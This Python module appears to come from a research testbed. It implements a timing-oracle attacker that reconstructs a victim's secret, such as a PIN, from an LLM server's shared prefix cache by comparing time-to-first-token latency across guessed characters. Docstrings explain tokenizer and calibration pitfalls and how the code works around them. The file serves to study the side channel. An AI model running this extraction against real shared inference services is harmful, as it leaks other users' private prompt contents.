"""Adaptive timing-oracle attacker.

Reproduces the attack class described in "The Early Bird Catches the Leak"
and "I Know What You Asked" (see README's literature list): the attacker
only ever observes wall-clock latency (`ttft_ms`) for prompts it chooses to
send. It never receives a cache-hit/miss label, model output text, or any
other signal — that boundary is structural here, the same way Track 1/2 keep
hidden ground truth out of acting-agent code: this module's functions are
typed to accept only a `probe_fn: Callable[[str], float]`, never a
`PrefixCacheServer` or a `RequestResult` (see
`server/prefix_cache_server.py`'s docstring on `RequestResult` for the
field it must never read).

**A real finding from running this against the real local model, not a
documented-but-untested caveat:** the first working version of this module
assumed plain digits tokenize stably regardless of what follows them (e.g.
that `tokenize("...PIN is 4")` and `tokenize("...PIN is 44")` share the same
leading tokens). Running the actual extraction loop against
`sshleifer/tiny-gpt2`'s real BPE tokenizer falsified that assumption:
`"...PIN is 44"`, tokenized standalone, BPE-merges the two digits into a
*single* token that does not appear at all in the tokenization of
`"...PIN is 4471..."` (where more text follows the "44"), because BPE merge
decisions are not prefix-stable — the same leading substring can tokenize
differently depending on what comes after it. The practical effect: a naive
character-concatenation probe can silently stop sharing a real cache prefix
with the victim's sequence partway through extraction, degrading accuracy
without any error or signal that something went wrong. (This is exactly
what the literature's papers mean by a "token-by-token," not
"character-by-character," search — see README's citations.)

The fix implemented here (`extract_secret`'s `separator` parameter): insert
a fixed non-digit delimiter between guessed characters (e.g. `"4-4-7-1"`
instead of `"4471"`). A non-digit character breaks BPE's cross-digit merge,
so each digit tokenizes identically whether or not more text follows it —
confirmed empirically (see `results/tokenizer_boundary_diagnostic_notes.md`
for the exact before/after token-ID comparison this fix was derived from).
This does narrow the demo to delimited secrets (a real, common secret shape
— license keys, formatted PINs, most API key formats — but not every
possible secret string), which is a real scope boundary, not a hidden one.
"""
from __future__ import annotations

import secrets
import statistics
from dataclasses import dataclass, field
from typing import Callable, List, Sequence

DEFAULT_ALPHABET: Sequence[str] = tuple("0123456789")

ProbeFn = Callable[[str], float]


@dataclass
class CalibrationResult:
    hit_samples_ms: List[float]
    miss_samples_ms: List[float]

    @property
    def mean_hit_ms(self) -> float:
        return statistics.mean(self.hit_samples_ms)

    @property
    def mean_miss_ms(self) -> float:
        return statistics.mean(self.miss_samples_ms)


@dataclass
class ExtractionAttempt:
    position: int
    candidate_ttft_ms: dict
    chosen_char: str


@dataclass
class ExtractionResult:
    reconstructed_secret: str
    queries_used: int
    calibration: CalibrationResult
    per_position: List[ExtractionAttempt] = field(default_factory=list)


class TimingOracleAttacker:
    """Attacker with a single capability: `probe_fn(prompt) -> ttft_ms`.

    `samples_per_candidate` defaults to 1, not repeated for noise reduction.
    A real bug found while investigating Phase 1's Finding 3 (see
    `results/PHASE2_NOISE_FLOOR_INVESTIGATION.md`): repeated samples of the
    *same* candidate digit share a prefix with each other (e.g. two probes
    for wrong-digit "7" differ only in their trailing per-sample nonce), so
    once one sample is cached, later samples of that same wrong digit can
    match against their own earlier sibling instead of the victim's real
    sequence — artificially deepening a wrong candidate's apparent match and
    closing the gap the attack depends on. This is real and worth avoiding,
    even though it turned out not to be the explanation for Finding 3 itself
    (that investigation isolated the effect and found the underlying
    single-token signal is unmeasurably small on this testbed regardless).
    Reduce noise by running multiple independent trials (fresh server per
    trial) at the caller level instead of raising this above 1."""

    def __init__(
        self,
        probe_fn: ProbeFn,
        alphabet: Sequence[str] = DEFAULT_ALPHABET,
        samples_per_candidate: int = 1,
    ) -> None:
        self._probe_fn = probe_fn
        self._alphabet = alphabet
        self._samples_per_candidate = samples_per_candidate
        self._queries_used = 0

    def _probe_mean(self, prompt: str, n: int) -> float:
        """Averages `n` samples of the same logical probe for noise
        reduction — but never sends the literal same text twice. A second
        real bug found by running this against the real server (not the
        tokenizer-boundary one; see this module's docstring): resampling
        one candidate's exact prompt text repeatedly means, from the
        *second* sample onward, the probe is no longer testing against the
        victim's cache — it's testing against its own first sample, which
        the server has since cached verbatim. That drives every candidate's
        later samples toward an artificially fast, near-identical time
        regardless of whether the candidate is correct, washing out exactly
        the signal `extract_secret` depends on. Appending a fresh random
        suffix per sample means only the first `len(prompt)` characters are
        ever at stake for cache matching, and no sample can ever collide
        with an earlier one from this same call."""
        samples = []
        for _ in range(n):
            probe_text = f"{prompt}\n{secrets.token_hex(4)}"
            samples.append(self._probe_fn(probe_text))
            self._queries_used += 1
        return statistics.mean(samples)

    def calibrate_self_reference(
        self, filler_prefix: str, num_nonces: int = 6, calibration_marker: str = "~CAL~"
    ) -> CalibrationResult:
        """Self-calibration: the attacker never needs any secret knowledge or
        server-side ground truth to learn "what does a hit look like to me."
        It submits distinct novel probes (guaranteed cache misses, since no
        one else has sent that exact nonce before), then re-submits the same
        text (now guaranteed cache hits, from its own prior submission).

        Two contamination risks, both guarded against here (found by this
        module's own test suite,
        `tests/test_track3_phase1.py::TestTimingOracleAttackerWithFakeProbe`,
        before either ever shipped):

        1. Nonces sharing a common textual pattern with each other (e.g.
           sequentially numbered "nonce-0000"/"nonce-0001") let later "miss"
           probes partially hit on earlier nonces' shared structure,
           inflating the miss bucket's apparent cache reuse and shrinking
           the hit/miss gap this calibration exists to measure.
        2. A nonce's content accidentally starting with a character that is
           itself a member of `alphabet` can alias with a real extraction
           candidate at position 0 (e.g. a random hex nonce beginning with
           the digit "7" looks, to a longest-prefix-match cache, identical
           to the real extraction candidate "7" up to that point) — a false
           timing advantage for the wrong digit, unrelated to the real
           secret. `calibration_marker` is prepended to every nonce
           specifically to make this impossible: as long as
           `calibration_marker[0]` is not itself in `alphabet`, no nonce can
           ever out-match a real candidate at any position, because the two
           diverge at the very first character after `filler_prefix`.
        """
        if calibration_marker and calibration_marker[0] in self._alphabet:
            raise ValueError(
                "calibration_marker must not start with a character in the "
                "extraction alphabet, or calibration nonces can alias with "
                "real candidates and contaminate the miss baseline"
            )
        nonces = [
            f"{filler_prefix}{calibration_marker}{secrets.token_hex(8)}"
            for _ in range(num_nonces)
        ]
        miss_samples = [self._probe_mean(text, 1) for text in nonces]
        hit_samples = [self._probe_mean(text, 1) for text in nonces]
        return CalibrationResult(hit_samples_ms=hit_samples, miss_samples_ms=miss_samples)

    def extract_secret(
        self, prefix_template: str, secret_length: int, separator: str = ""
    ) -> ExtractionResult:
        """Reconstructs `secret_length` characters appended after
        `prefix_template`, using only relative TTFT across candidates at
        each position — never an absolute threshold — since the correct
        candidate at each position always yields the lowest mean TTFT among
        that position's candidates (a strictly-longer cache match than any
        wrong candidate), making this a self-relative decision, not one that
        depends on calibration accuracy. `calibrate_self_reference` is run
        first anyway, to report the signal-to-noise gap as evidence.

        `separator` is inserted between guessed characters when building
        each probe (e.g. `"-"` reconstructs `"4-4-7-1"` on the wire while
        `reconstructed_secret` still reports the plain `"4471"`). See this
        module's docstring for why a non-empty separator matters against a
        real BPE tokenizer. Default `""` preserves plain concatenation for
        alphabets/tokenizers where that's not a concern (e.g. the fake
        dependency-injected probes in `tests/test_track3_phase1.py`)."""
        calibration = self.calibrate_self_reference(prefix_template)

        chosen_chars: List[str] = []
        per_position: List[ExtractionAttempt] = []
        for position in range(secret_length):
            candidate_ttft = {}
            for candidate in self._alphabet:
                probe_text = prefix_template + separator.join(chosen_chars + [candidate])
                candidate_ttft[candidate] = self._probe_mean(
                    probe_text, self._samples_per_candidate
                )
            chosen = min(candidate_ttft, key=candidate_ttft.get)
            chosen_chars.append(chosen)
            per_position.append(
                ExtractionAttempt(
                    position=position, candidate_ttft_ms=candidate_ttft, chosen_char=chosen
                )
            )

        return ExtractionResult(
            reconstructed_secret="".join(chosen_chars),
            queries_used=self._queries_used,
            calibration=calibration,
            per_position=per_position,
        )
